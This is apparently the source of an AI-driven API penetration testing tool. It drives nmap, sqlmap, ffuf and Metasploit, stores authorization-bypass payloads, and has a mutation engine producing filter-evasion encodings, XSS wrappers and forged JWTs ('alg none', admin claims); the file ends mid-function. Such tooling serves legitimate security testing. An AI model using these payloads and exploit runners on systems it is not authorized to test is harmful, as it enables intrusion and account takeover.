import sys
import argparse
import logging
import math
import json
import subprocess
import time
import requests
from bs4 import BeautifulSoup
from datetime import datetime
import socket
import os
import tempfile
import threading
from queue import Queue
import asyncio
import aiohttp
from aiohttp import ClientTimeout
import torch
import torch.nn as nn
from torch.optim import Adam
import numpy as np
from sklearn.cluster import KMeans
from sklearn.metrics import silhouette_score
import yaml
import click
from fastapi import FastAPI, Query, HTTPException
import uvicorn
from jinja2 import Template
from playwright.async_api import async_playwright
import base64
import re
import random
import urllib.parse
import html
import zlib
import quopri
from string import ascii_letters
import unicodedata
import cryptography.fernet
import codecs
from loguru import logger
from pathlib import Path as _Path

# Key rotation manager
from gemini_key_manager import GeminiKeyManager

# ---------------- Logging ----------------
logger.add("ai_api_pentester.log", rotation="10 MB", level="DEBUG")  # file sink stays
logger.add("ai_api_pentester_errors.log", rotation="5 MB", level="ERROR")  # error-only sink

# Runtime tracing toggles (controlled by CLI/API)
RUNTIME = {
    "TRACE_LLM": False,
    "TRACE_HTTP": False,
}
_CONSOLE_SINK_ID = None

def setup_logging(verbose: bool = False, log_level: str = "INFO", force_trace: bool = False):
    """
    Configures a pretty colorized console sink.
    - Keeps the file sink above intact.
    - Escalates console to TRACE when any trace_* flag is on.
    """
    global _CONSOLE_SINK_ID
    # Normalize level name
    lvl = (log_level or "INFO").upper()
    if force_trace:
        lvl = "TRACE"
    elif verbose and lvl not in ("TRACE", "DEBUG"):
        # --verbose implies DEBUG unless user explicitly asked for TRACE
        lvl = "DEBUG"

    # (Re)attach a pretty console sink
    try:
        # remove existing console sink if any
        if _CONSOLE_SINK_ID is not None:
            logger.remove(_CONSOLE_SINK_ID)
    except Exception:
        pass
    fmt = "<green>{time:YYYY-MM-DD HH:mm:ss.SSS}</green> | <level>{level:<7}</level> | <cyan>{name}</cyan>:<cyan>{function}</cyan>:<cyan>{line}</cyan> - <level>{message}</level>"
    _CONSOLE_SINK_ID = logger.add(sys.stdout, level=lvl, colorize=True, enqueue=True, format=fmt)


# ---------------- Config ----------------
try:
    with open('config.yaml', 'r') as f:
        CONFIG = yaml.safe_load(f) or {}
except Exception:
    CONFIG = {}

# ---------------- Key Pool ----------------
try:
    KEY_MANAGER = GeminiKeyManager(
        path=CONFIG.get("api_keys_file", "APIkeys.json"),
        per_minute=int(CONFIG.get("gemini_rpm", 12)),
        per_day=int(CONFIG.get("gemini_rpd", 45))
    )
    logger.info("GeminiKeyManager initialized.")
except Exception as e:
    KEY_MANAGER = None
    logger.error(f"Key manager init failed: {e}. Falling back to env GEMINI_API_KEY if present.")

# ---------------- LLM & HTTP settings ----------------
GEMINI_API_URL = 'https://generativelanguage.googleapis.com/v1beta/models/gemini-1.5-flash:generateContent'

# Concurrency caps (safe defaults)
HTTP_SEMAPHORE = asyncio.Semaphore(int(CONFIG.get("http_max_concurrency", 10)))
LLM_SEMAPHORE  = asyncio.Semaphore(int(CONFIG.get("llm_max_concurrency", 2)))

# Seclists base
SECLISTS_BASE = CONFIG.get('seclists_base', "/usr/share/seclists")
AVAILABLE_WORDLISTS = []

# === Baseline/Run persistence ===
_RESP_BASE = _Path("responses"); _RESP_BASE.mkdir(exist_ok=True)
def _ep_id(url, method):
    try:
        from hashlib import sha1
        return sha1(f"{method}:{url}".encode()).hexdigest()
    except Exception:
        return re.sub(r'[^a-zA-Z0-9]', '_', f"{method}_{url}")[:64]

async def save_baseline(ep, resp):
    try:
        eid = _ep_id(ep.get("url"), ep.get("method", "GET"))
        with open(_RESP_BASE / f"{eid}_baseline.json", "w") as f:
            json.dump(resp, f, indent=2, default=str)
    except Exception as e:
        logger.error(f"save_baseline error: {e}")

def save_run(ep, payload_id, resp):
    try:
        eid = _ep_id(ep.get("url"), ep.get("method", "GET"))
        run_dir = _RESP_BASE / eid
        run_dir.mkdir(exist_ok=True)
        with open(run_dir / f"{payload_id}.json", "w") as f:
            json.dump(resp, f, indent=2, default=str)
    except Exception as e:
        logger.error(f"save_run error: {e}")

def diff_against_baseline(ep, resp):
    try:
        eid = _ep_id(ep.get("url"), ep.get("method", "GET"))
        base = json.load(open(_RESP_BASE / f"{eid}_baseline.json"))
        return {
            "status_change": (base.get('status'), resp.get('status')),
            "len_delta": len(str(resp.get('content'))) - len(str(base.get('content')))
        }
    except Exception:
        return {}
# === End persistence ===

def load_wordlists(base_dir):
    global AVAILABLE_WORDLISTS
    if not os.path.isdir(base_dir):
        AVAILABLE_WORDLISTS = []
        return
    AVAILABLE_WORDLISTS = [os.path.join(root, file) for root, _, files in os.walk(base_dir) for file in files]
load_wordlists(SECLISTS_BASE)
# ------------- Wordlist helpers & ffuf utilities -------------
def find_wordlist(preferred_names):
    if not AVAILABLE_WORDLISTS:
        return None
    prefs = [n.lower() for n in (preferred_names if isinstance(preferred_names, (list, tuple)) else [preferred_names])]
    for name in prefs:
        for wl in AVAILABLE_WORDLISTS:
            if name in wl.lower():
                return wl
    return None

def ensure_numeric_wordlist(path_hint=None, start=0, stop=100000, zfill=0):
    # Prefer common Seclists numeric files
    try:
        for candidate in ["numbers.txt", "raft-large-numbers.txt", "raft-small-numbers.txt",
                          "10-million-password-list-top-1000000.txt"]:
            wl = find_wordlist(candidate)
            if wl and Path(wl).exists():
                return wl
        if path_hint and Path(path_hint).exists():
            return path_hint
    except Exception:
        pass
    # Synthesize locally if none found
    synth = _Path("numeric_wordlist.txt")
    if not synth.exists():
        with synth.open("w") as f:
            for i in range(start, stop):
                s = str(i).zfill(zfill) if zfill else str(i)
                f.write(s + "\n")
    return str(synth)

def build_ffuf_url_for_param(target, param_name):
    from urllib.parse import urlparse, parse_qsl, urlencode, urlunparse
    p = urlparse(target)
    q = dict(parse_qsl(p.query, keep_blank_values=True))
    if param_name:
        q[param_name] = "FUZZ"
    else:
        if q:
            k = next(iter(q))
            q[k] = "FUZZ"
        else:
            q["q"] = "FUZZ"
    return urlunparse((p.scheme, p.netloc, p.path, p.params, urlencode(q, doseq=True), p.fragment))

def build_ffuf_url(target, param_name=None):
    from urllib.parse import urlparse, parse_qsl
    if param_name:
        return build_ffuf_url_for_param(target, param_name)
    p = urlparse(target)
    if p.query:
        q = dict(parse_qsl(p.query, keep_blank_values=True))
        numeric_key = None
        for k, v in q.items():
            if (k.lower() in ("id","uid","userid","user_id","imei","msisdn","phone","account","acc","order","txn","txn_id")) \
               or (isinstance(v, str) and v.isdigit()):
                numeric_key = k
                break
        return build_ffuf_url_for_param(target, numeric_key)
    return target.rstrip('/') + '/FUZZ'

def summarize_ffuf_json(ffuf_json):
    results = ffuf_json.get("results", []) if isinstance(ffuf_json, dict) else []
    statuses, lengths, words, lines = {}, {}, {}, {}
    sample = []
    for r in results:
        st = r.get("status"); ln = r.get("length"); wd = r.get("words"); li = r.get("lines")
        statuses[st] = statuses.get(st, 0) + 1
        lengths[ln]  = lengths.get(ln, 0) + 1
        words[wd]    = words.get(wd, 0) + 1
        lines[li]    = lines.get(li, 0) + 1
        if len(sample) < 10:
            sample.append({k: r.get(k) for k in ("status","length","words","lines","url")})
    return {
        "total": len(results),
        "unique_status": sorted([k for k in statuses.keys() if k is not None]),
        "unique_length": sorted([k for k in lengths.keys() if k is not None]),
        "unique_words":  sorted([k for k in words.keys() if k is not None]),
        "unique_lines":  sorted([k for k in lines.keys() if k is not None]),
        "status_counts": statuses,
        "length_counts": lengths,
        "sample": sample
    }

# ---------------- Utilities ----------------
async def resolve_host(target, timeout=5):
    loop = asyncio.get_running_loop()
    try:
        host = target.split('://')[-1] if '://' in target else target
        host = host.split('/')[0]
        ip = await loop.run_in_executor(None, lambda: socket.gethostbyname(host))
        logger.info(f"Resolved {target} to {ip}")
        return ip
    except Exception as e:
        logger.error(f"Resolve failed: {e}")
        return None

async def run_subprocess(cmd):
    logger.debug(f"Running subprocess: {' '.join(cmd)}")
    process = await asyncio.create_subprocess_exec(*cmd, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.PIPE)
    stdout, stderr = await process.communicate()
    if process.returncode != 0:
        logger.error(f"Command failed: {cmd}, Error: {stderr.decode(errors='ignore')}")
        return f"Error: {stderr.decode(errors='ignore')}"
    return stdout.decode(errors='ignore')

# ---------------- External tools (tuned for stdout) ----------------
async def nmap_scan(target, options="", chat=None, observations=None):
    ip = await resolve_host(target)
    if not ip:
        return "Resolve failed"
    if chat and observations:
        prompt = f"Generate optimal nmap command options for target {target} based on observations: {json.dumps(observations.get('recon', {}))}. Default: -sV -oN - -Pn {options}. Return JSON: {{\"options\": \"command options\"}}"
        res = await chat.send_message(prompt)
        cmd_options = res.get('options', f'-sV -oN - -Pn {options}')
    else:
        cmd_options = f'-sV -oN - -Pn {options}'
    cmd = ['nmap'] + cmd_options.split() + [ip]
    return await run_subprocess(cmd)
    
async def nuclei_scan(target, tags=""):
    cmd = ['nuclei', '-u', target, '-tags', tags, '-o', '-']  # Output to stdout for capture
    return await run_subprocess(cmd)

async def sqlmap_scan(target, options="", chat=None, observations=None):
    if chat and observations:
        prompt = f"Generate optimal sqlmap command for target {target} based on observations: {json.dumps(observations.get('injection', {}))}. Default: -u {target} {options}. Return JSON: {{\"options\": \"command options\"}}"
        res = await chat.send_message(prompt)
        cmd_options = res.get('options', f'-u {target} {options}')
    else:
        cmd_options = f'-u {target} {options}'
    cmd = ['sqlmap'] + cmd_options.split()
    return await run_subprocess(cmd)

async def gobuster_dir(target, wordlist=None, chat=None, observations=None):
    if chat and observations:
        prompt = f"Select best wordlist from AVAILABLE_WORDLISTS: {AVAILABLE_WORDLISTS} for gobuster dir on {target} based on observations: {json.dumps(observations.get('recon', {}))}. Return JSON: {{\"wordlist\": \"path\"}}"
        res = await chat.send_message(prompt)
        wordlist = res.get('wordlist', AVAILABLE_WORDLISTS[0] if AVAILABLE_WORDLISTS else "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt")
    else:
        wordlist = wordlist or (AVAILABLE_WORDLISTS[0] if AVAILABLE_WORDLISTS else "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt")
    # stdout (no '-o -')
    cmd = ['gobuster', 'dir', '-u', target, '-w', wordlist]
    return await run_subprocess(cmd)

async def nikto_scan(target):
    # stdout
    cmd = ['nikto', '-h', target]
    return await run_subprocess(cmd)

async def metasploit_exploit(module, options, chat=None, observations=None):
    if chat and observations:
        prompt = f"Optimize metasploit command for module {module} options {options} based on vulns: {json.dumps(observations.get('cves', []))}. Return JSON: {{\"command\": \"full msfconsole command\"}}"
        res = await chat.send_message(prompt)
        cmd_x = res.get('command', f'use {module}; set {options}; exploit -j -z; exit')
    else:
        cmd_x = f'use {module}; set {options}; exploit -j -z; exit'
    cmd = ['msfconsole', '-q', '-x', cmd_x]
    return await run_subprocess(cmd)

async def subfinder_enum(target):
    cmd = ['subfinder', '-d', target]
    return await run_subprocess(cmd)

async def ffuf_fuzz(target, wordlist=None, chat=None, observations=None, param_name=None):
    """
    Smarter ffuf runner:
    - Places FUZZ at the correct position (query param preferred, else path)
    - Auto-selects a suitable wordlist (numbers for numeric-looking params, else a directory/content list)
    - Self-heals common errors: missing wordlist path, misplaced /FUZZ
    - Returns parsed JSON (if any) and also saves a summary file
    """
    import datetime as _dt
    # Select FUZZ location
    fuzz_url = build_ffuf_url(target, param_name=param_name)

    # Select wordlist
    wl = wordlist
    numeric_hint = bool(param_name and param_name.lower() in
                        ("id","uid","userid","user_id","imei","msisdn","phone","account","acc","order","txn","txn_id"))
    if wl is None:
        if numeric_hint or ("imei=" in target.lower()):
            wl = ensure_numeric_wordlist()
        else:
            wl = find_wordlist(["raft-large-words.txt","directory-list-2.3-medium.txt","common.txt"]) \
                 or "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt"

    # Run
    cmd = ['ffuf', '-u', fuzz_url, '-w', wl, '-of', 'json']
    result = await run_subprocess(cmd)

    # Heal: missing wordlist / misplaced FUZZ
    if isinstance(result, str) and result.strip().lower().startswith("error:"):
        low = result.lower()
        if "no such file or directory" in low or "stat " in low:
            wl = ensure_numeric_wordlist() if numeric_hint else (find_wordlist(["raft-large-words.txt","directory-list-2.3-medium.txt","common.txt"]) or ensure_numeric_wordlist(stop=10000))
            cmd = ['ffuf', '-u', fuzz_url, '-w', wl, '-of', 'json']
            result = await run_subprocess(cmd)
        if isinstance(result, str) and result.strip().lower().startswith("error:") and ('/FUZZ' in fuzz_url and '?' in target):
            fuzz_url = build_ffuf_url_for_param(target, None)
            cmd = ['ffuf', '-u', fuzz_url, '-w', wl, '-of', 'json']
            result = await run_subprocess(cmd)

    # Parse JSON
    try:
        ffuf_out = json.loads(result) if isinstance(result, str) else (result if isinstance(result, dict) else {"error": str(result)})
    except Exception:
        ffuf_out = {"error": result}

    # Summarize & persist
    ts = _dt.datetime.now().isoformat().replace(":", "-")
    summary = summarize_ffuf_json(ffuf_out if isinstance(ffuf_out, dict) else {})
    try:
        with open(f'ffuf_summary_{ts}.json', 'w') as f:
            json.dump({"cmd": cmd, "target": target, "fuzz_url": fuzz_url, "wordlist": wl, "summary": summary, "raw": ffuf_out}, f, indent=2, default=str)
    except Exception as e:
        logger.error(f"Failed to save ffuf summary: {e}")
    try:
        if observations is not None:
            observations.setdefault('ffuf', []).append({"ts": ts, "cmd": cmd, "summary": summary, "fuzz_url": fuzz_url, "wordlist": wl})
    except Exception as e:
        logger.error(f"Failed to update observations with ffuf summary: {e}")
    return ffuf_out


# ---------------- HTTP helper (rate-friendly) ----------------
async def send_http_request(url, method="GET", payload=None, headers=None, proxies=None, allow_redirects=True):
    curl_cmd = f"curl -X {method} '{url}'"
    if headers:
        for k, v in headers.items():
            curl_cmd += f" -H '{k}: {v}'"
    if payload:
        curl_cmd += f" -d '{json.dumps(payload) if isinstance(payload, dict) else payload}'"
    logger.log("TRACE", f"[HTTP] ⇨ Equivalent curl: {curl_cmd}") if RUNTIME.get("TRACE_HTTP") else logger.debug(f"Equivalent curl: {curl_cmd}")

    async with HTTP_SEMAPHORE:
        timeout = ClientTimeout(total=int(CONFIG.get("http_timeout_seconds", 30)))
        async with aiohttp.ClientSession(timeout=timeout) as session:
            try:
                _t0 = time.perf_counter()
                proxy = proxies.get('http') if proxies else None
                if method == "POST":
                    async with session.post(url, data=payload, headers=headers, proxy=proxy, allow_redirects=allow_redirects) as resp:
                        _out = await process_response(resp)
                elif method == "PUT":
                    async with session.put(url, data=payload, headers=headers, proxy=proxy, allow_redirects=allow_redirects) as resp:
                        _out = await process_response(resp)
                elif method == "DELETE":
                    async with session.delete(url, data=payload, headers=headers, proxy=proxy, allow_redirects=allow_redirects) as resp:
                        _out = await process_response(resp)
                else:
                    async with session.get(url, params=payload, headers=headers, proxy=proxy, allow_redirects=allow_redirects) as resp:
                        _out = await process_response(resp)
                _elapsed_ms = (time.perf_counter() - _t0) * 1000.0
                if isinstance(_out, dict):
                    _ct = _out.get("headers", {}).get("Content-Type", "")
                    _size = len((_out.get("content") or "").encode("utf-8", errors="ignore"))
                    if RUNTIME.get("TRACE_HTTP"):
                        logger.log("TRACE", f"[HTTP] ⇦ {method} {url} | status={_out.get('status')} ct='{_ct}' bytes={_size} time={_elapsed_ms:.1f}ms")
                return _out


            except Exception as e:
                logger.error(f"HTTP error: {e}")
                return {"status": 0, "headers": {}, "content": str(e), "json": None}

async def process_response(resp):
    try:
        text = await resp.text()
    except Exception:
        text = ""
    ct = resp.headers.get('Content-Type', '') if resp and resp.headers else ''
    parsed_json = None
    if 'json' in ct.lower():
        try:
            parsed_json = json.loads(text)
        except Exception:
            parsed_json = None
    return {
        "status": getattr(resp, 'status', 0),
        "headers": dict(resp.headers) if getattr(resp, 'headers', None) else {},
        "content": text,
        "json": parsed_json
    }

# ---------------- Headless browser (optional) ----------------
async def browser_automation(url, script=None, scroll_full=False, capture_screenshot=False):
    async with async_playwright() as p:
        browser = await p.chromium.launch(headless=True)
        page = await browser.new_page()
        await page.goto(url)
        if scroll_full:
            previous_height = await page.evaluate('document.body.scrollHeight')
            while True:
                await page.evaluate('window.scrollTo(0, document.body.scrollHeight)')
                await asyncio.sleep(random.uniform(1, 3))
                new_height = await page.evaluate('document.body.scrollHeight')
                if new_height == previous_height:
                    break
                previous_height = new_height
        if script:
            result = await page.evaluate(script)
        else:
            result = await page.content()
        if capture_screenshot:
            await page.screenshot(path='full_page_screenshot.png', full_page=True)
        await browser.close()
        return result

# ---------------- Payload banks & helpers ----------------
OWASP_API_PAYLOADS = {
    # (unchanged content; truncated in this comment for brevity)
    # Keep the same payloads you already had in your file
    "API1_Broken_Object_Level_Authorization": [
        "/api/objects/1",
        "/api/objects/2",
        "/api/objects/admin",
        "/api/objects/999999",
        "/api/objects/-1",
        "/api/objects/%00",
        "/api/objects/1%20OR%201=1",
        "/api/objects/object_id=1&user_id=override",
        "/api/resources?access_level=private&bypass=true",
        "/api/objects/MQ==",
        "/api/objects/00000000-0000-0000-0000-000000000001",
        "/api/objects/../admin",
        "/api/objects/[1,2,3]",
        "/api/objects/id=1%0Auser=admin",
        "/api/objects/1;user=admin",
        "/api/objects/?id=1&related=private_data",
        "/api/objects/1?fields=*,password",
        "/api/objects/hash:5f4dcc3b5aa765d61d8327deb882cf99",
        "/api/objects/%E2%80%8B1",
        "/api/objects/1%23comment",
        "/api/objects/id=1&override_auth=true&debug=1",
        "/api/users/1/update?role=admin",
        "/api/files/1/download?owner=other_user",
        "/api/objects/id=1||id=2",
        "/api/objects/id=1%252f2",
        "/api/objects/id=admin%00",
        "/api/objects/id=1&tenant=other",
        "/api/objects/id=1&version=draft",
        "/graphql?query={object(id:\"1\"){privateField}}",
        "/api/objects/id=1&bypass=acl_check=false"
    ],
    # ... keep the rest of your payload dict exactly as before ...
}
HACKTRICKS_URLS = {
    "API1_Broken_Object_Level_Authorization": "https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Cheat_Sheet.html",
    "IDOR_Advanced": "https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Cheat_Sheet.html",
    "API2_Broken_Authentication": "https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html",
    "API3_Broken_Object_Property_Level_Authorization": "https://cheatsheetseries.owasp.org/cheatsheets/Mass_Assignment_Cheat_Sheet.html",
    "API4_Unrestricted_Resource_Consumption": "https://cheatsheetseries.owasp.org/cheatsheets/Rate_Limiting_Cheat_Sheet.html",
    "API5_Broken_Function_Level_Authorization": "https://cheatsheetseries.owasp.org/cheatsheets/Access_Control_Cheat_Sheet.html",
    "API6_Unrestricted_Access_to_Sensitive_Business_Flows": "https://owasp.org/API-Security/editions/2023/en/0xa6-unrestricted-access-to-sensitive-business-flows/",
    "API7_Server_Side_Request_Forgery": "https://cheatsheetseries.owasp.org/cheatsheets/Server_Side_Request_Forgery_Prevention_Cheat_Sheet.html",
    "API8_Security_Misconfiguration": "https://cheatsheetseries.owasp.org/cheatsheets/Security_Misconfiguration_Prevention_Cheat_Sheet.html",
    "API9_Improper_Inventory_Management": "https://owasp.org/API-Security/editions/2023/en/0xa9-improper-inventory-management/",
    "API10_Unsafe_Consumption_of_APIs": "https://owasp.org/API-Security/editions/2023/en/0xaa-unsafe-consumption-of-apis/",
    "API8_Injection": "https://cheatsheetseries.owasp.org/cheatsheets/Injection_Prevention_Cheat_Sheet.html",
}

async def get_payloads(vuln_type, session, chat):
    static = OWASP_API_PAYLOADS.get(vuln_type, [])
    url = HACKTRICKS_URLS.get(vuln_type)
    ref = ""
    if url:
        try:
            resp = await session.get(url, timeout=ClientTimeout(total=10))
            if resp.status == 200:
                text = await resp.text()
                soup = BeautifulSoup(text, 'html.parser')
                main_content = soup.find('div', {'id': 'app'}) or soup.body
                ref = main_content.get_text(separator='\n', strip=True)[:5000]
        except Exception as e:
            logger.error(f"Failed to fetch HackTricks for {vuln_type}: {e}")
    prompt = f"Generate 10 advanced payloads for {vuln_type} based on latest techniques and this reference from HackTricks: {ref}. Return as JSON: {{\"payloads\": [\"payload1\", \"payload2\", ...]}}"
    res = await chat.send_message(prompt)
    dynamic = res.get('payloads', [])
    return static + dynamic

async def select_and_modify_payloads(vuln_type, chat, observations):
    all_payloads = OWASP_API_PAYLOADS.get(vuln_type, [])
    prompt = f"From these payloads: {json.dumps(all_payloads)}, select 5-10 most relevant for {vuln_type} based on observations: {json.dumps(observations, default=str)}. Then, suggest modifications for dynamism (e.g., adapt to endpoint specifics). Return JSON: {{\"selected\": [\"sel1\", ...], \"modified\": [\"mod1\", ...]}}"
    res = await chat.send_message(prompt)
    selected = res.get('selected', all_payloads[:10])
    modified = res.get('modified', [])
    return selected + modified

# Progressive mutation controls
PROGRESSIVE_MUTATIONS = (CONFIG.get('progressive_mutations', True) if isinstance(CONFIG, dict) else True)
CURRENT_MUTATION_LEVEL = 1
DEFAULT_MAX_MUTATION_LEVEL = (CONFIG.get('mutation_max_level', 6) if isinstance(CONFIG, dict) else 6)

def mutate_payload(payload, level=1, mutation_type='general'):
    if PROGRESSIVE_MUTATIONS:
        level = min(level, CURRENT_MUTATION_LEVEL)

    mutations = [payload]

    def random_whitespace():
        return random.choice([' ', '\t', '\n', '\r', '\f', '\v', '&#x09;', '&#x0A;', '&#x0D;', '&#x20;'])
    def insert_random_ws(s):
        return ''.join(c + random_whitespace() if random.random() > 0.7 else c for c in s)
    def html_entity_decimal(s, semicolon=True):
        return ''.join(f'&#{ord(c)}{";" if semicolon else ""}' for c in s)
    def html_entity_hex(s, semicolon=True):
        return ''.join(f'&#x{ord(c):x}{";" if semicolon else ""}' for c in s)
    def fragment_string(s, context='js'):
        if context == 'js':
            parts = [s[i:i+random.randint(1, max(1, len(s)//4))] for i in range(0, len(s), random.randint(1, max(1, len(s)//4)))]
            return '(' + ' + '.join(f'"{part}"' for part in parts) + ')'
        elif context == 'sql':
            parts = [s[i:i+random.randint(1, max(1, len(s)//4))] for i in range(0, len(s), random.randint(1, max(1, len(s)//4)))]
            return ' || '.join(f"'{part}'" for part in parts)
        return s
    def homoglyph_replace(s):
        homoglyphs = {
            'a': 'а', 'b': 'Ь', 'c': 'ϲ', 'd': 'ԁ', 'e': 'е', 'f': 'ſ', 'g': 'ɡ',
            'h': 'һ', 'i': 'і', 'j': 'ј', 'k': 'κ', 'l': 'ӏ', 'm': 'м', 'n': 'ո',
            'o': 'о', 'p': 'р', 'q': 'ԛ', 'r': 'г', 's': 'ѕ', 't': 'ţ', 'u': 'ս',
            'v': 'ν', 'w': 'ԝ', 'x': 'х', 'y': 'у', 'z': 'ꮓ',
            'A': 'А', 'B': 'Β', 'C': 'Ϲ', 'D': 'Ԁ', 'E': 'Ε', 'F': 'Ϝ', 'G': 'Ԍ',
        }
        return ''.join(random.choice([c, homoglyphs.get(c.lower(), c)]) for c in s)
    def polyglot_wrap(s):
        return f"javascript:/*--></title></style></textarea></script></xmp><svg/onload='+/`\"`+/onmouseover=1/+/[*/[]/+{s};//'"

    if level >= 1:
        mutations += [payload.upper(), payload.lower(), base64.b64encode(payload.encode()).decode()]
        mutations += [base64.urlsafe_b64encode(payload.encode()).decode(), base64.b32encode(payload.encode()).decode()]
        mutations += [base64.b85encode(payload.encode()).decode()]
    if level >= 2:
        mutations += [urllib.parse.quote(payload), urllib.parse.quote_plus(payload)]
        mutations += [''.join('%' + hex(ord(c))[2:].upper().zfill(2) for c in payload)]
        mutations += [''.join('\\' + oct(ord(c))[2:].zfill(3) for c in payload)]
        mutations += [payload.replace(' ', '/**/'), payload.replace(' ', '%09'), payload.replace(' ', '%20')]
        mutations += [payload.replace(' ', '&#x20;'), payload.replace(' ', random_whitespace())]
    if level >= 3:
        mutations += [''.join('\\u{:04x}'.format(ord(c)) for c in payload)]
        mutations += [''.join('\\x{:02x}'.format(ord(c)) for c in payload)]
        mutations += [html.escape(payload), html.escape(payload, quote=False)]
        mutations += [f"/*{payload}*/", f"<!--{payload}-->", f"-- {payload}"]
        try:
            mutations += [payload.encode('utf-16be').decode('utf-8', 'ignore')]
            mutations += [payload.encode('utf-32').decode('utf-8', 'ignore')]
            mutations += [payload.encode('utf-7').decode('utf-8', 'ignore')]
        except Exception:
            pass
    if level >= 4:
        mutations += [urllib.parse.quote(urllib.parse.quote(payload)), base64.b64encode(urllib.parse.quote(payload).encode()).decode()]
        mutations += [html.escape(urllib.parse.quote(payload))]
        mutations += ["'';" + payload, "null " + payload, payload + ";--"]
        rand_str = ''.join(random.choice(ascii_letters) for _ in range(random.randint(5, 15)))
        mutations += [f"/*{rand_str}*/{payload}/*{rand_str}*/"]
        mutations += ['\u200b'.join(c for c in payload), '\u200c'.join(c for c in payload), '\u200d'.join(c for c in payload)]
    if level >= 5:
        mutations += ['String.fromCharCode(' + ','.join(str(ord(c)) for c in payload) + ')']
        mutations += [f"eval(atob('{base64.b64encode(payload.encode()).decode()}'))"]
        rot13_trans = str.maketrans('abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ', 'nopqrstuvwxyzabcdefghijklmNOPQRSTUVWXYZABCDEFGHIJKLM')
        mutations += [payload.translate(rot13_trans)]
        mutations += [' '.join(format(ord(c), '08b') for c in payload)]
        mutations += ['0x' + ''.join(hex(ord(c))[2:] for c in payload)]
    if level >= 6:
        compressed = zlib.compress(payload.encode())
        mutations += [base64.b64encode(compressed).decode()]
        mutations += [quopri.encodestring(payload.encode()).decode()]
        mutations += [payload[::-1]]
        mixed = ''.join(random.choice([c.upper(), c.lower()]) for c in payload)
        mutations += [mixed]
        ws_inserted = insert_random_ws(payload)
        import re as _re
        mutations += [_re.sub(r'\s+', random_whitespace(), ws_inserted)]
    if level >= 7:
        mutations += [html_entity_decimal(payload), html_entity_decimal(payload, False)]
        mutations += [html_entity_hex(payload), html_entity_hex(payload, False)]
        if mutation_type == 'xss':
            mutations += [''.join(chr(ord(c) + 128) if ord(c) < 128 else c for c in payload)]
    if level >= 8:
        mutations += [homoglyph_replace(payload)]
        if random.random() > 0.5:
            mutations += [payload.replace('', '\0')]
        if 'javascript:' in payload.lower():
            mutations += [re.sub(r'(?i)javascript:', f'jav{random_whitespace()}ascript:', payload)]
    if level >= 9:
        mutations += [fragment_string(payload, 'js') if mutation_type == 'xss' else fragment_string(payload, 'sql')]
        if mutation_type == 'xss':
            mutations += [f'<img src=x onerror={payload}>', f'<svg onload={payload}>', f'<a onmouseover={payload}>xxs</a>']
    if level >= 10:
        if mutation_type == 'xss':
            mutations += [polyglot_wrap(payload)]
        for _ in range(3):
            chain = payload
            for __ in range(random.randint(2, 4)):
                mut_func = random.choice([urllib.parse.quote, lambda x: base64.b64encode(x.encode()).decode(), html.escape, insert_random_ws, homoglyph_replace])
                chain = mut_func(chain)
            mutations += [chain]

    # API/JWT specifics
    if mutation_type == 'api' or 'Authorization' in payload:
        if 'Bearer' in payload:
            parts = payload.split(' ')
            if len(parts) > 1:
                token = parts[1]
                token_parts = token.split('.')
                if len(token_parts) == 3:
                    header, claims, sig = token_parts
                    mutations.append(f"Bearer {base64.urlsafe_b64encode(b'{{\"typ\":\"JWT\",\"alg\":\"none\"}}').decode().rstrip('=')}.{claims}.")
                    mutations.append(f"Bearer {base64.urlsafe_b64encode(b'{{\"typ\":\"JWT\",\"alg\":\"HS256\"}}').decode().rstrip('=').rstrip('=')}.{claims}.fakesig")
                    mutations.append(f"Bearer {header}.{claims}.")
                    try:
                        decoded_header = json.loads(base64.urlsafe_b64decode(header + '=='))
                        decoded_claims = json.loads(base64.urlsafe_b64decode(claims + '=='))
                        decoded_claims['role'] = 'admin'
                        decoded_claims['sub'] = 'admin'
                        decoded_claims['exp'] = int(time.time()) + 86400
                        new_header = base64.urlsafe_b64encode(json.dumps(decoded_header).encode()).decode().rstrip('=')
                        new_claims = base64.urlsafe_b64encode(json.dumps(decoded_claims).encode()).decode().rstrip('=')
                        mutations.append(f"Bearer {new_header}.{new_claims}.{sig}")
                    except Exception:
                        pass
        if 'Basic' in payload:
            mutations.append("Basic " + base64.b64encode(b'admin:password').decode())
            mutations.append("Basic " + base64.b64encode(b'user:pass').decode())
            mutations.append("Basic aW52YWxpZA==")

    mutations += ["", "invalid", "Bearer ", "Basic "]
    # Dedup
    return list(dict.fromkeys(mutations))

def try_decode(content):
    decodings = []
    try:
        decodings.append(base64.b64decode(content).decode())
    except Exception:
        pass
    try:
        decodings.append(codecs.decode(content, 'rot_13'))
    except Exception:
        pass
    for key in range(1, 256):
        try:
            decoded = ''.join(chr(ord(c) ^ key) for c in content)
            if decoded.isprintable():
                decodings.append(decoded)
                break
        except Exception:
            pass
    try:
        f = cryptography.fernet.Fernet(b'placeholder_key_here==')
        decodings.append(f.decrypt(content.encode()).decode())
    except Exception:
        pass
    return decodings

# ---------------- Simple ML bits ----------------
class AdvancedAutoencoder(nn.Module):
    def __init__(self, input_dim):
        super().__init__()
        self.encoder = nn.Sequential(nn.Linear(input_dim, 64), nn.ReLU(), nn.Linear(64, 32), nn.ReLU(), nn.Linear(32, 16))
        self.decoder = nn.Sequential(nn.Linear(16, 32), nn.ReLU(), nn.Linear(32, 64), nn.ReLU(), nn.Linear(64, input_dim))
    def forward(self, x):
        return self.decoder(self.encoder(x))

def train_ml_model(data, epochs=200):
    if data.shape[0] == 0:
        return None
    input_dim = data.shape[1]
    model = AdvancedAutoencoder(input_dim)
    optimizer = Adam(model.parameters(), lr=0.001)
    criterion = nn.MSELoss()
    data_tensor = torch.tensor(data, dtype=torch.float32)
    for epoch in range(epochs):
        output = model(data_tensor)
        loss = criterion(output, data_tensor)
        optimizer.zero_grad()
        loss.backward()
        optimizer.step()
    return model

def detect_ml_anomalies(model, data):
    if model is None or data.shape[0] == 0:
        return []
    data_tensor = torch.tensor(data, dtype=torch.float32)
    outputs = model(data_tensor)
    losses = nn.MSELoss(reduction='none')(outputs, data_tensor).mean(dim=1)
